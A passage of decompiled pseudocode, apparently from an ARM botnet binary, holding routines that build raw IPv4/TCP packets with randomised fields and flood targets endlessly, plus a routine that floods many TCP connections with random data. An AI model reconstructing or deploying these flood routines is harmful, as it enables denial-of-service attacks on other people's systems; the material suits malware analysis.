  ushort *puVar30;
  uint uVar31;
  uint uVar32;
  uint uVar33;
  uint uVar34;
  uint uVar35;
  int iVar36;
  uint uVar37;
  int *piVar38;
  undefined1 auVar39 [16];
  undefined8 uVar40;
  uint local_60;
  uint local_58;
  uint local_54;
  uint local_48;
  uint local_44;
  uint local_40;
  uint local_3c;
  uint local_38;
  undefined4 local_34;
  int local_30;
  int local_2c;
  
  pcVar28 = *(char **)(param_1 + 0x18);
  if (pcVar28 == (char *)0x0) {
    uVar33 = 0;
    local_40 = 0x520;
    uVar31 = 0;
    goto LAB_0003dbb8;
  }
  uVar33 = 0;
  uVar31 = 0;
  if (*(int *)(param_1 + 0x10) < 1) {
LAB_0003dae4:
    iVar18 = *(int *)(param_1 + 0x10);
    if (iVar18 < 1) goto LAB_0003db48;
LAB_0003db04:
    iVar19 = 0;
    pcVar22 = pcVar28;
    do {
      if (*pcVar22 == '\x01') {
        if (*(undefined2 **)(pcVar28 + iVar19 * 0xc + 4) != (undefined2 *)0x0) {
          uVar33 = FUN_0005d280(**(undefined2 **)(pcVar28 + iVar19 * 0xc + 4));
          goto LAB_0003db48;
        }
        break;
      }
      iVar19 = iVar19 + 1;
      pcVar22 = pcVar22 + 0xc;
    } while (iVar18 != iVar19);
    uVar33 = 0;
    iVar18 = *(int *)(param_1 + 0x10);
  }
  else {
    iVar18 = 0;
    pcVar22 = pcVar28;
    do {
      if (*pcVar22 == '\0') {
        if (*(undefined2 **)(pcVar28 + iVar18 * 0xc + 4) != (undefined2 *)0x0) {
          uVar31 = FUN_0005d280(**(undefined2 **)(pcVar28 + iVar18 * 0xc + 4));
          goto LAB_0003dae4;
        }
        break;
      }
      iVar18 = iVar18 + 1;
      pcVar22 = pcVar22 + 0xc;
    } while (*(int *)(param_1 + 0x10) != iVar18);
    uVar31 = 0;
    iVar18 = *(int *)(param_1 + 0x10);
    if (0 < iVar18) goto LAB_0003db04;
LAB_0003db48:
    iVar18 = *(int *)(param_1 + 0x10);
  }
  if (iVar18 < 1) {
    local_40 = 0x520;
  }
  else {
    local_40 = 0x520;
    iVar19 = 0;
    pcVar22 = pcVar28;
    do {
      if (*pcVar22 == '\x02') {
        if (*(undefined2 **)(pcVar28 + iVar19 * 0xc + 4) != (undefined2 *)0x0) {
          local_40 = FUN_0005d280(**(undefined2 **)(pcVar28 + iVar19 * 0xc + 4));
        }
        break;
      }
      iVar19 = iVar19 + 1;
      pcVar22 = pcVar22 + 0xc;
    } while (iVar18 != iVar19);
  }
LAB_0003dbb8:
  iVar18 = FUN_0005aa20(*(undefined4 *)(param_1 + 0xc),4);
  if ((iVar18 != 0) && (iVar19 = FUN_0005d44c(2,3,6), iVar19 != -1)) {
    local_34 = 1;
    iVar2 = FUN_0005d34c(iVar19,0,3,&local_34,4);
    if (iVar2 != -1) {
      iVar2 = *(int *)(param_1 + 0xc);
      if (0 < iVar2) {
        uVar3 = (local_40 + 0x12 >> 1) + 1;
        uVar34 = uVar3 & 0xfffffffc;
        iVar36 = 0;
        do {
          iVar2 = *(int *)(param_1 + 0x14);
          puVar4 = (undefined2 *)FUN_0005aa20(0x5e6,1);
          *(undefined2 **)(iVar18 + iVar36 * 4) = puVar4;
          FUN_00061140(puVar4 + 5,0,0x5dc);
          puVar4[4] = 0x640;
          *puVar4 = 0x45;
          puVar4[2] = (short)DAT_00086880 + (short)DAT_00086868;
          uVar26 = DAT_00086870 ^ DAT_00086880;
          uVar32 = DAT_00086874 ^ DAT_00086884;
          uVar20 = DAT_00086878 ^ DAT_00086868;
          DAT_00086878 = uVar20 ^ DAT_00086870 << 0x11;
          DAT_00086880 = uVar32 << 0xd | uVar26 >> 0x13;
          DAT_00086884 = uVar26 << 0xd | uVar32 >> 0x13;
          uVar6 = DAT_00086874 << 0x11;
          DAT_00086874 = DAT_0008687c ^ DAT_0008686c ^ DAT_00086874;
          DAT_0008687c = DAT_0008687c ^ DAT_0008686c ^ (uVar6 | DAT_00086870 >> 0xf);
          DAT_00086868 = uVar26 ^ DAT_00086868;
          DAT_0008686c = uVar32 ^ DAT_0008686c;
          DAT_00086870 = uVar20 ^ DAT_00086870;
          uVar1 = FUN_0005d1a8(local_40 + 0x28 & 0xffff);
          puVar4[1] = uVar1;
          puVar4[3] = 0;
          uVar5 = FUN_00051bac();
          *(undefined4 *)(puVar4 + 6) = uVar5;
          local_3c = DAT_00086870;
          local_44 = DAT_0008686c;
          *(undefined4 *)(puVar4 + 8) = *(undefined4 *)(iVar2 + iVar36 * 0x18);
          puVar23 = (undefined8 *)(puVar4 + 10);
          if (uVar33 == 0) {
            uVar20 = local_3c ^ DAT_00086880;
            local_48 = DAT_0008687c ^ local_44 ^ (DAT_00086874 << 0x11 | local_3c >> 0xf);
            uVar26 = DAT_00086874 ^ DAT_00086884;
            local_38 = DAT_0008687c ^ local_44 ^ DAT_00086874;
            local_58 = uVar20 << 0xd | uVar26 >> 0x13;
            local_60 = uVar26 << 0xd | uVar20 >> 0x13;
            uVar20 = uVar20 ^ DAT_00086868;
            local_54 = DAT_00086878 ^ DAT_00086868 ^ local_3c << 0x11;
            uVar6 = DAT_00086880 + DAT_00086868 & 0xffff;
            local_3c = DAT_00086878 ^ DAT_00086868 ^ local_3c;
            local_44 = uVar26 ^ local_44;
          }
          else {
            local_38 = DAT_00086874;
            local_54 = DAT_00086878;
            local_48 = DAT_0008687c;
            uVar6 = uVar33;
            uVar20 = DAT_00086868;
            local_60 = DAT_00086880;
            local_58 = DAT_00086884;
          }
          uVar1 = FUN_0005d1a8(uVar6);
          *(undefined2 *)puVar23 = uVar1;
          uVar6 = uVar31;
          if (uVar31 == 0) {
            uVar32 = local_48 ^ local_44;
            local_48 = uVar32 ^ (local_38 << 0x11 | local_3c >> 0xf);
            uVar6 = local_38 ^ local_58;
            uVar35 = local_3c ^ local_60;
            local_44 = uVar6 ^ local_44;
            local_58 = uVar35 << 0xd | uVar6 >> 0x13;
            uVar26 = local_60 + uVar20;
            local_60 = uVar6 << 0xd | uVar35 >> 0x13;
            uVar6 = local_54 ^ uVar20;
            local_54 = uVar6 ^ local_3c << 0x11;
            local_3c = uVar6 ^ local_3c;
            local_38 = uVar32 ^ local_38;
            uVar6 = uVar26 & 0xffff;
            uVar20 = uVar35 ^ uVar20;
          }
          uVar1 = FUN_0005d1a8(uVar6);
          puVar4[0xb] = uVar1;
          *(uint *)(puVar4 + 0xe) = local_60 + uVar20 & 0xffff;
          puVar4[0x10] = puVar4[0x10] & 0xc00f | 0x1050;
          local_60 = local_3c ^ local_60;
          uVar35 = local_60 ^ uVar20;
          local_58 = local_38 ^ local_58;
          uVar27 = local_58 << 0xd | local_60 >> 0x13;
          *(uint *)(puVar4 + 0xc) = uVar27 + uVar35 & 0xffff;
          uVar6 = local_54 ^ uVar20 ^ local_3c;
          uVar27 = uVar6 ^ uVar27;
          uVar26 = local_48 ^ local_44 ^ local_38;
          uVar24 = uVar26 ^ (local_60 << 0xd | local_58 >> 0x13);
          uVar7 = uVar27 ^ uVar35;
          uVar21 = uVar24 << 0xd | uVar27 >> 0x13;
          puVar4[0x11] = (short)uVar21 + (short)uVar7;
          uVar32 = local_48 ^ local_44 ^ (local_38 << 0x11 | local_3c >> 0xf) ^ local_58 ^ local_44;
          uVar25 = uVar32 ^ uVar26;
          uVar37 = uVar25 ^ (uVar27 << 0xd | uVar24 >> 0x13);
          uVar35 = local_54 ^ uVar20 ^ local_3c << 0x11 ^ uVar35;
          uVar20 = uVar35 ^ uVar6;
          uVar21 = uVar20 ^ uVar21;
          uVar27 = uVar37 << 0xd | uVar21 >> 0x13;
          DAT_00086884 = uVar21 << 0xd | uVar37 >> 0x13;
          uVar24 = uVar24 ^ local_58 ^ local_44;
          uVar26 = uVar32 ^ (uVar26 << 0x11 | uVar6 >> 0xf) ^ uVar24;
          DAT_0008686c = uVar37 ^ uVar24;
          uVar21 = uVar21 ^ uVar7;
          DAT_0008687c = uVar26 ^ (uVar25 << 0x11 | uVar20 >> 0xf);
          uVar7 = uVar35 ^ uVar6 << 0x11 ^ uVar7;
          DAT_00086878 = uVar7 ^ uVar20 << 0x11;
          uVar7 = uVar7 ^ uVar20;
          uVar26 = uVar26 ^ uVar25;
          uVar20 = 0;
          uVar6 = uVar21;
          local_44 = DAT_00086878;
          local_3c = DAT_0008687c;
          local_38 = DAT_00086884;
          if (local_40 < 8) {
            DAT_00086868 = uVar21;
            DAT_00086870 = uVar7;
            DAT_00086874 = uVar26;
            DAT_00086880 = uVar27;
            local_58 = DAT_0008686c;
            if (local_40 != 0) {
LAB_0003e1ec:
              DAT_00086870 = DAT_00086878 ^ uVar21 ^ uVar7;
              DAT_00086878 = DAT_00086878 ^ uVar21 ^ uVar7 << 0x11;
              uVar6 = uVar7 ^ uVar27;
              DAT_0008687c = local_3c ^ local_58 ^ (uVar26 << 0x11 | uVar7 >> 0xf);
              DAT_00086874 = local_3c ^ local_58 ^ uVar26;
              uVar26 = uVar26 ^ local_38;
              DAT_0008686c = uVar26 ^ local_58;
              DAT_00086884 = uVar6 << 0xd | uVar26 >> 0x13;
              DAT_00086868 = uVar6 ^ uVar21;
              DAT_00086880 = uVar26 << 0xd | uVar6 >> 0x13;
              local_30 = uVar27 + uVar21;
              local_2c = local_38 + local_58 + (uint)CARRY4(uVar27,uVar21);
              FUN_00036ed0((int)puVar4 + uVar20 + 0x28,&local_30,local_40 - uVar20);
            }
          }
          else {
            do {
              piVar38 = (int *)((int)puVar4 + uVar20 + 0x28);
              *piVar38 = uVar27 + uVar6;
              piVar38[1] = local_38 + DAT_0008686c + (uint)CARRY4(uVar27,uVar6);
              local_3c = local_3c ^ DAT_0008686c;
              DAT_0008687c = local_3c ^ (uVar26 << 0x11 | uVar7 >> 0xf);
              uVar21 = uVar7 ^ uVar27;
              local_38 = uVar26 ^ local_38;
              DAT_00086884 = uVar21 << 0xd | local_38 >> 0x13;
              uVar27 = local_38 << 0xd | uVar21 >> 0x13;
              uVar21 = uVar21 ^ uVar6;
              DAT_0008686c = local_38 ^ DAT_0008686c;
              uVar32 = uVar20 + 0x10;
              uVar20 = uVar20 + 8;
              DAT_00086878 = local_44 ^ uVar6 ^ uVar7 << 0x11;
              uVar7 = local_44 ^ uVar6 ^ uVar7;
              uVar26 = local_3c ^ uVar26;
              uVar6 = uVar21;
              local_44 = DAT_00086878;
              local_3c = DAT_0008687c;
              local_38 = DAT_00086884;
            } while (uVar32 <= local_40);
            DAT_00086868 = uVar21;
            DAT_00086870 = uVar7;
            DAT_00086874 = uVar26;
            DAT_00086880 = uVar27;
            local_58 = DAT_0008686c;
            if (uVar20 < local_40) goto LAB_0003e1ec;
          }
          puVar4[5] = 0;
          iVar2 = FUN_0005d280(*puVar4);
          iVar8 = FUN_0005d280(puVar4[1]);
          iVar9 = FUN_0005d280(puVar4[2]);
          iVar10 = FUN_0005d280(puVar4[3]);
          iVar11 = FUN_0005d280(puVar4[4]);
          iVar12 = FUN_0005d280(puVar4[5]);
          iVar13 = FUN_0005d280(puVar4[6]);
          iVar14 = FUN_0005d280(puVar4[7]);
          iVar15 = FUN_0005d280(puVar4[8]);
          iVar16 = FUN_0005d280(puVar4[9]);
          uVar6 = iVar2 + iVar8 + iVar9 + iVar10 + iVar11 + iVar12 + iVar13 + iVar14 + iVar15 +
                  iVar16;
          if (0xffff < uVar6) {
            do {
              uVar6 = (uVar6 >> 0x10) + (uVar6 & 0xffff);
            } while (uVar6 >> 0x10 != 0);
          }
          auVar39 = ZEXT816(0);
          uVar20 = *(uint *)(puVar4 + 6);
          uVar26 = *(uint *)(puVar4 + 8);
          puVar4[0x12] = 0;
          puVar4[5] = ~(ushort)uVar6;
          puVar17 = puVar23;
          uVar6 = uVar34;
          do {
            uVar40 = *puVar17;
            puVar17 = puVar17 + 1;
            uVar6 = uVar6 - 4;
            auVar39 = VectorAdd(auVar39,uVar40,2,1);
          } while (uVar6 != 0);
          uVar40 = VectorAdd(auVar39._0_8_,auVar39._8_8_,4);
          iVar9 = (int)uVar40 + (int)((ulonglong)uVar40 >> 0x20);
          puVar29 = (ushort *)((int)puVar23 + uVar34 * 2);
          iVar8 = FUN_0005d1a8(local_40 + 0x14 & 0xffff);
          iVar2 = local_40 + 0x14 + uVar34 * -2;
          uVar6 = local_40 + uVar34 * -2 + 0x16;
          if (uVar3 != uVar34) {
            do {
              uVar32 = uVar6;
              puVar30 = puVar29 + 1;
              uVar6 = uVar32 - 2;
              iVar9 = iVar9 + (uint)*puVar29;
              puVar29 = puVar30;
            } while (3 < uVar6);
            iVar2 = uVar32 - 4;
          }
          if (iVar2 == 1) {
            iVar9 = iVar9 + (uint)(byte)*puVar29;
          }
          iVar2 = FUN_0005d1a8(*(undefined1 *)((int)puVar4 + 9));
          uVar6 = iVar8 + (uVar20 >> 0x10) + (uVar20 & 0xffff) + (uVar26 >> 0x10) +
                  (uVar26 & 0xffff) + iVar9 + iVar2;
          if (0xffff < uVar6) {
            do {
              uVar6 = (uVar6 >> 0x10) + (uVar6 & 0xffff);
            } while (uVar6 >> 0x10 != 0);
          }
          iVar2 = *(int *)(param_1 + 0xc);
          iVar36 = iVar36 + 1;
          puVar4[0x12] = ~(ushort)uVar6;
        } while (iVar36 < iVar2);
      }
      do {
        do {
        } while (iVar2 < 1);
        iVar36 = 0;
        iVar8 = 8;
        do {
          FUN_0005d31c(iVar19,*(undefined4 *)(iVar18 + iVar36 * 4),local_40 + 0x28,0x4000,
                       *(int *)(param_1 + 0x14) + iVar8,0x10);
          iVar2 = *(int *)(param_1 + 0xc);
          iVar36 = iVar36 + 1;
          iVar8 = iVar8 + 0x18;
        } while (iVar36 < iVar2);
      } while( true );
    }
    FUN_00062d9c(iVar19);
  }
  FUN_0005a88c(0);
  FUN_00060528();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_0003e4c0 @ 0003e4c0
// ---------------------------------------------------------

void FUN_0003e4c0(int param_1)

{
  undefined2 uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  int *piVar5;
  int iVar6;
  int iVar7;
  undefined4 *puVar8;
  char *pcVar9;
  int extraout_r2;
  uint uVar10;
  int iVar11;
  uint uVar12;
  uint uVar13;
  uint *puVar14;
  uint uVar15;
  uint *puVar16;
  char *pcVar17;
  int iVar18;
  uint uVar19;
  undefined4 uVar20;
  undefined1 *puVar21;
  uint uVar22;
  bool bVar23;
  undefined8 uVar24;
  undefined1 local_7128 [28672];
  int local_128;
  int local_124;
  uint local_120;
  uint local_11c;
  uint local_118;
  uint local_114;
  uint local_110;
  int local_10c;
  uint local_108;
  uint local_104;
  uint local_100;
  uint *local_fc;
  uint *local_f8;
  uint local_f4;
  undefined1 *local_f0;
  int local_ec;
  uint local_e8;
  uint local_e4;
  undefined4 local_e0;
  int local_dc;
  undefined8 local_d8;
  undefined8 uStack_d0;
  uint local_c8 [4];
  uint local_b8;
  undefined4 uStack_b4;
  uint local_a8;
  undefined4 uStack_a4;
  uint local_98;
  undefined4 uStack_94;
  uint local_88;
  undefined4 uStack_84;
  uint local_78;
  undefined4 uStack_74;
  uint local_68;
  undefined4 uStack_64;
  uint local_58;
  undefined4 uStack_54;
  int local_48;
  int local_44;
  
  pcVar17 = *(char **)(param_1 + 0x18);
  if (pcVar17 == (char *)0x0) {
    uVar12 = 0x200;
    local_ec = 0;
    uVar20 = 0;
    local_e4 = 0;
    uVar15 = 0;
    local_120 = 0;
  }
  else {
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar6 = 0;
      pcVar9 = pcVar17;
      do {
        if (*pcVar9 == '\0') {
          if (*(undefined2 **)(pcVar17 + iVar6 * 0xc + 4) != (undefined2 *)0x0) {
            uVar20 = FUN_0005d280(**(undefined2 **)(pcVar17 + iVar6 * 0xc + 4));
            iVar6 = *(int *)(param_1 + 0x10);
            goto joined_r0x0003e560;
          }
          break;
        }
        iVar6 = iVar6 + 1;
        pcVar9 = pcVar9 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar6);
    }
    uVar20 = 0;
    iVar6 = *(int *)(param_1 + 0x10);
joined_r0x0003e560:
    uVar12 = 0x200;
    if (0 < iVar6) {
      uVar12 = 0x200;
      iVar7 = 0;
      pcVar9 = pcVar17;
      do {
        if (*pcVar9 == '\x02') {
          if (*(undefined2 **)(pcVar17 + iVar7 * 0xc + 4) != (undefined2 *)0x0) {
            uVar12 = FUN_0005d280(**(undefined2 **)(pcVar17 + iVar7 * 0xc + 4));
          }
          break;
        }
        iVar7 = iVar7 + 1;
        pcVar9 = pcVar9 + 0xc;
      } while (iVar6 != iVar7);
    }
    iVar6 = 0;
    uVar15 = 0;
    local_120 = 0;
    pcVar9 = pcVar17;
    if (0 < *(int *)(param_1 + 0x10)) {
      do {
        if (*pcVar9 == '\x03') {
          if (*(undefined2 **)(pcVar17 + iVar6 * 0xc + 4) != (undefined2 *)0x0) {
            local_120 = FUN_0005d280(**(undefined2 **)(pcVar17 + iVar6 * 0xc + 4));
            goto LAB_0003e620;
          }
          break;
        }
        iVar6 = iVar6 + 1;
        pcVar9 = pcVar9 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar6);
      local_120 = 0;
    }
LAB_0003e620:
    if (*(int *)(param_1 + 0x10) < 1) {
LAB_0003e670:
      iVar6 = *(int *)(param_1 + 0x10);
    }
    else {
      iVar6 = 0;
      pcVar9 = pcVar17;
      do {
        if (*pcVar9 == '\x04') {
          if (*(undefined2 **)(pcVar17 + iVar6 * 0xc + 4) != (undefined2 *)0x0) {
            uVar15 = FUN_0005d280(**(undefined2 **)(pcVar17 + iVar6 * 0xc + 4));
            goto LAB_0003e670;
          }
          break;
        }
        iVar6 = iVar6 + 1;
        pcVar9 = pcVar9 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar6);
      uVar15 = 0;
      iVar6 = *(int *)(param_1 + 0x10);
    }
    if (0 < iVar6) {
      iVar7 = 0;
      pcVar9 = pcVar17;
      do {
        if (*pcVar9 == '\x06') {
          uVar10 = *(uint *)(pcVar17 + iVar7 * 0xc + 8);
          local_ec = *(int *)(pcVar17 + iVar7 * 0xc + 4);
          goto LAB_0003e6cc;
        }
        iVar7 = iVar7 + 1;
        pcVar9 = pcVar9 + 0xc;
      } while (iVar6 != iVar7);
    }
    uVar10 = 0;
    local_ec = 0;
LAB_0003e6cc:
    local_e4 = uVar10;
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar6 = 0;
      pcVar9 = pcVar17;
      do {
        if (*pcVar9 == '\n') {
          if (*(undefined2 **)(pcVar17 + iVar6 * 0xc + 4) != (undefined2 *)0x0) {
            uVar2 = FUN_0005d280(**(undefined2 **)(pcVar17 + iVar6 * 0xc + 4));
            local_110 = uVar2;
            if (0x3ff < uVar2) {
              local_110 = 0x400;
            }
            local_f0 = (undefined1 *)((int)&local_128 - (local_110 * 0x1c + 7 & 0x1fff8));
            if (uVar2 != 0) goto LAB_0003e77c;
            local_10c = 1;
            goto LAB_0003e7f0;
          }
          break;
        }
        iVar6 = iVar6 + 1;
        pcVar9 = pcVar9 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar6);
    }
  }
  local_f0 = local_7128;
  local_110 = 0x400;
LAB_0003e77c:
  local_e8 = uVar15;
  iVar18 = *(int *)(param_1 + 0xc);
  iVar7 = *(int *)(param_1 + 0x14);
  uVar1 = FUN_0005d1a8(uVar20);
  iVar6 = 0;
  uVar15 = 0;
  do {
    iVar11 = uVar15 - ((int)uVar15 / iVar18) * iVar18;
    puVar8 = (undefined4 *)(local_f0 + iVar6);
    *puVar8 = 0xffffffff;
    uVar15 = uVar15 + 1;
    iVar6 = iVar6 + 0x1c;
    *(undefined2 *)(puVar8 + 3) = 2;
    puVar8[1] = 0;
    puVar8[2] = 0;
    *(undefined2 *)((int)puVar8 + 0xe) = uVar1;
    puVar8[4] = *(undefined4 *)(iVar7 + iVar11 * 0x18);
  } while (local_110 != uVar15);
  local_10c = 0;
  uVar10 = local_e4;
  uVar15 = local_e8;
LAB_0003e7f0:
  uVar2 = 0;
  uVar20 = 0;
  iVar6 = 0;
  iVar7 = 0;
  if (local_ec == 0) {
    uVar10 = uVar12;
  }
  uVar10 = uVar10 & 0xffff;
  local_104 = local_120;
  if (uVar15 == 0) {
    local_104 = uVar10;
  }
  if (local_120 == 0) {
    local_104 = uVar10;
  }
  local_124 = (uVar15 - local_120) + 1;
  local_128 = (uint)(0xfffffffe < uVar15 - local_120) - (uint)(uVar15 < local_120);
  local_108 = (uint)(local_120 == 0 || uVar15 <= local_120);
  uVar15 = local_110;
  puVar21 = local_f0;
  local_100 = uVar10;
  do {
    do {
      local_dc = 0;
      local_e0 = 4;
    } while (local_10c != 0);
    uVar12 = 0;
    do {
      uVar4 = local_100;
      puVar14 = (uint *)(puVar21 + uVar12 * 0x1c);
      puVar16 = puVar14 + 1;
      uVar3 = *puVar16;
      if (uVar3 == 0) {
        uVar4 = FUN_0005d44c(2,1,0);
        *puVar14 = uVar4;
        if (uVar4 != 0xffffffff) {
          uVar3 = FUN_0005a8bc(uVar4,3,0);
          FUN_0005a8bc(uVar4,4,uVar3 | 0x800);
          piVar5 = (int *)FUN_0005a858();
          *piVar5 = 0;
          iVar18 = FUN_0005d0ec(*puVar14,puVar14 + 3);
          bVar23 = iVar18 == -1;
          if (bVar23) {
            iVar18 = *piVar5;
          }
          if (bVar23 && iVar18 == 0x73) {
            *puVar16 = 1;
            uVar4 = FUN_00062d38();
            puVar14[2] = uVar4;
          }
          else {
            FUN_00062d9c(*puVar14);
            puVar14[2] = 0;
          }
        }
      }
      else if (uVar3 == 2) {
        if (local_ec == 0) {
          uVar3 = local_104;
          local_fc = puVar16;
          local_f8 = puVar14;
          local_f4 = uVar12;
          if (local_108 == 0) {
            uVar3 = DAT_00086878 ^ DAT_00086868;
            DAT_00086878 = uVar3 ^ DAT_00086870 << 0x11;
            uVar19 = DAT_00086870 ^ DAT_00086880;
            uVar22 = DAT_0008687c ^ DAT_0008686c;
            uVar10 = DAT_00086874 ^ DAT_00086884;
            DAT_0008687c = uVar22 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
            bVar23 = CARRY4(DAT_00086880,DAT_00086868);
            iVar11 = DAT_00086880 + DAT_00086868;
            iVar18 = DAT_00086884 + DAT_0008686c;
            DAT_00086884 = uVar19 << 0xd | uVar10 >> 0x13;
            DAT_00086868 = uVar19 ^ DAT_00086868;
            DAT_0008686c = uVar10 ^ DAT_0008686c;
            DAT_00086870 = uVar3 ^ DAT_00086870;
            DAT_00086874 = uVar22 ^ DAT_00086874;
            DAT_00086880 = uVar10 << 0xd | uVar19 >> 0x13;
            FUN_00037430(iVar11,iVar18 + (uint)bVar23,local_124,local_128);
            uVar3 = extraout_r2 + local_120;
            uVar10 = uVar4;
          }
          local_e4 = thunk_FUN_0005b8cc();
          if (local_e4 == 0) {
            local_e4 = 0;
          }
          else {
            uVar4 = 0;
            puVar21 = local_f0;
            uVar12 = local_f4;
            puVar14 = local_f8;
            puVar16 = local_fc;
            uVar10 = local_100;
            uVar15 = local_110;
            if (uVar3 < 8) {
              if (uVar3 != 0) {
LAB_0003ecb8:
                local_118 = DAT_00086878 ^ DAT_00086868 ^ DAT_00086870;
                DAT_00086878 = DAT_00086878 ^ DAT_00086868 ^ DAT_00086870 << 0x11;
                uVar15 = DAT_00086870 ^ DAT_00086880;
                local_11c = DAT_0008687c ^ DAT_0008686c ^ DAT_00086874;
                DAT_0008687c = DAT_0008687c ^ DAT_0008686c ^
                               (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
                uVar12 = DAT_00086874 ^ DAT_00086884;
                local_48 = DAT_00086880 + DAT_00086868;
                local_44 = DAT_00086884 + DAT_0008686c + (uint)CARRY4(DAT_00086880,DAT_00086868);
                DAT_00086868 = uVar15 ^ DAT_00086868;
                DAT_0008686c = uVar12 ^ DAT_0008686c;
                DAT_00086870 = local_118;
                DAT_00086874 = local_11c;
                DAT_00086880 = uVar12 << 0xd | uVar15 >> 0x13;
                DAT_00086884 = uVar15 << 0xd | uVar12 >> 0x13;
                local_114 = DAT_00086878;
                FUN_00036ed0(local_e4 + uVar4,&local_48,uVar3 - uVar4);
                uVar12 = local_f4;
                puVar14 = local_f8;
                puVar16 = local_fc;
                uVar10 = local_100;
                uVar15 = local_110;
                puVar21 = local_f0;
              }
            }
            else {
              do {
                uVar19 = DAT_0008687c ^ DAT_0008686c;
                *(int *)(local_e4 + uVar4) = DAT_00086880 + DAT_00086868;
                ((int *)(local_e4 + uVar4))[1] =
                     DAT_00086884 + DAT_0008686c + (uint)CARRY4(DAT_00086880,DAT_00086868);
                DAT_0008687c = uVar19 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
                uVar13 = DAT_00086870 ^ DAT_00086880;
                uVar22 = DAT_00086874 ^ DAT_00086884;
                DAT_00086874 = uVar19 ^ DAT_00086874;
                DAT_0008686c = uVar22 ^ DAT_0008686c;
                DAT_00086884 = uVar13 << 0xd | uVar22 >> 0x13;
                DAT_00086880 = uVar22 << 0xd | uVar13 >> 0x13;
                uVar19 = DAT_00086878 ^ DAT_00086868;
                DAT_00086868 = uVar13 ^ DAT_00086868;
                DAT_00086878 = uVar19 ^ DAT_00086870 << 0x11;
                DAT_00086870 = uVar19 ^ DAT_00086870;
                uVar19 = uVar4 + 0x10;
                uVar4 = uVar4 + 8;
              } while (uVar19 <= uVar3);
              local_e8 = uVar3;
              if (uVar4 < uVar3) goto LAB_0003ecb8;
            }
          }
        }
        else {
          local_e4 = thunk_FUN_0005b8cc(uVar10);
          uVar3 = uVar10;
          if (local_e4 == 0) {
            local_e4 = 0;
          }
          else {
            FUN_00036ed0(local_e4,local_ec,uVar10);
          }
        }
        iVar18 = FUN_0005d2e8(*puVar14,local_e4,uVar3);
        if ((iVar18 == -1) && (piVar5 = (int *)FUN_0005a858(), *piVar5 != 0xb)) {
          FUN_00062d9c(*puVar14);
          *puVar16 = 0;
          puVar14[2] = 0;
        }
        if (local_e4 != 0) {
          thunk_FUN_0005ae1c(local_e4);
        }
      }
      else if (uVar3 == 1) {
        local_c8[0] = uVar2;
        local_c8[1] = uVar20;
        local_b8 = uVar2;
        uStack_b4 = uVar20;
        local_a8 = uVar2;
        uStack_a4 = uVar20;
        local_98 = uVar2;
        uStack_94 = uVar20;
        local_88 = uVar2;
        uStack_84 = uVar20;
        local_78 = uVar2;
        uStack_74 = uVar20;
        local_68 = uVar2;
        uStack_64 = uVar20;
        local_58 = uVar2;
        uStack_54 = uVar20;
        local_48 = iVar6;
        local_44 = iVar7;
        uVar4 = *puVar14;
        local_c8[uVar4 >> 5] = local_c8[uVar4 >> 5] | 1 << (uVar4 & 0x1f);
        local_d8 = DAT_0003ec00;
        uStack_d0 = DAT_0003ec08;
        iVar18 = FUN_0005dad8(uVar4 + 1,0);
        if (iVar18 == -1) {
          FUN_00062d9c(*puVar14);
          uVar4 = 0;
          *puVar16 = 0;
          puVar14[2] = 0;
        }
        else {
          if (iVar18 == 1) {
            FUN_0005d154(*puVar14,&local_dc,&local_e0);
            if (local_dc == 0) {
              *puVar16 = 2;
              puVar21 = local_f0;
            }
            else {
              FUN_00062d9c(*puVar14);
              *puVar16 = 0;
              puVar14[2] = 0;
              puVar21 = local_f0;
            }
            goto LAB_0003e8a4;
          }
          uVar4 = puVar14[2];
        }
        uVar24 = FUN_00062d38();
        puVar21 = local_f0;
        iVar18 = (int)((ulonglong)uVar24 >> 0x20);
        bVar23 = uVar4 + 5 < (uint)uVar24;
        if (0 < (int)(iVar18 + (uint)bVar23) != SBORROW4(-iVar18,(uint)bVar23)) {
          FUN_00062d9c(*puVar14);
          *puVar16 = 0;
          puVar14[2] = 0;
        }
      }
LAB_0003e8a4:
      uVar12 = uVar12 + 1;
    } while (uVar12 != uVar15);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_0003edd4 @ 0003edd4
// ---------------------------------------------------------

void FUN_0003edd4(int param_1)

{
  bool bVar1;
  char cVar2;
  char cVar3;
  short sVar4;
  undefined2 uVar5;
  int iVar6;
  int iVar7;
  int iVar8;
  uint uVar9;
  uint uVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  undefined4 uVar21;
  int iVar22;
  int iVar23;
  undefined8 *puVar24;
  char *pcVar25;
  int extraout_r2;
  int extraout_r2_00;
  uint uVar26;
  ushort *puVar27;
  ushort *puVar28;
  uint uVar29;
  uint uVar30;
  uint *puVar31;
  uint uVar32;
  char *pcVar33;
  undefined8 *puVar34;
  uint uVar35;
  undefined4 *puVar36;
  byte bVar37;
  int iVar38;
  uint uVar39;
  bool bVar40;
  bool bVar41;
  bool bVar42;
  undefined1 auVar43 [16];
  undefined8 uVar44;
  undefined8 uVar45;
  uint local_1b0;
  uint local_1a4;
  int local_1a0;
  int local_194;
  uint local_190;
  uint local_188;
  int local_17c;
  undefined4 local_160;
  int local_158;
  int local_154;
  short local_144;
  undefined2 local_142;
  undefined4 local_140;
  uint local_13c;
  ushort local_138;
  undefined2 local_136;
  undefined4 local_54;
  undefined1 auStack_50 [4];
  uint local_4c;
  undefined2 local_40;
  short local_3e;
  uint local_3c;
  undefined4 local_30;
  uint local_2c [2];
  
  pcVar33 = *(char **)(param_1 + 0x18);
  bVar40 = false;
  local_2c[0] = 0;
  if (pcVar33 == (char *)0x0) {
    uVar35 = 0x200;
    bVar1 = true;
    local_1b0 = 0;
    iVar22 = 0;
    local_17c = 0;
    local_188 = 0;
    local_1a0 = 0;
    local_1a4 = 0;
    local_160 = 0;
    local_190 = 0;
    bVar42 = true;
  }
  else {
